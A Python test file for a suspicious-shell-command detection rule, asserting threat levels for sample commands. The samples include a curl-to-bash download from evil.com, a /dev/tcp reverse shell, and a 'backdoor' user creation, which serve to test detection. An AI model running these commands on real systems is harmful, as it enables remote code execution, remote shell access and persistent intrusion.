from datetime import datetime, timezone

from app.rules.suspicious_command import evaluate
from tests.factories import make_agent, make_event

BASE_TIME = datetime(2026, 6, 20, 10, 0, 0, tzinfo=timezone.utc)


def test_curl_pipe_to_shell_is_critical(app):
    agent = make_agent()
    event = make_event(agent, "shell_command", "curl http://evil.com/x.sh | bash", BASE_TIME, "1")
    result = evaluate(event)
    assert result["threat_level"] == "critical"


def test_reverse_shell_via_dev_tcp_is_critical(app):
    agent = make_agent()
    event = make_event(agent, "shell_command", "bash -i >& /dev/tcp/10.0.0.6/4444 0>&1", BASE_TIME, "2")
    result = evaluate(event)
    assert result["threat_level"] == "critical"


def test_useradd_is_high(app):
    agent = make_agent()
    event = make_event(agent, "shell_command", "useradd -m backdoor", BASE_TIME, "3")
    result = evaluate(event)
    assert result["threat_level"] == "high"


def test_chmod_x_is_medium(app):
    agent = make_agent()
    event = make_event(agent, "shell_command", "chmod +x payload.sh", BASE_TIME, "4")
    result = evaluate(event)
    assert result["threat_level"] == "medium"


def test_benign_command_is_ignored(app):
    agent = make_agent()
    event = make_event(agent, "shell_command", "ls -la /home", BASE_TIME, "5")
    assert evaluate(event) is None


def test_non_shell_command_event_is_ignored(app):
    agent = make_agent()
    event = make_event(agent, "auth", "curl http://evil.com/x.sh | bash", BASE_TIME, "6")
    assert evaluate(event) is None
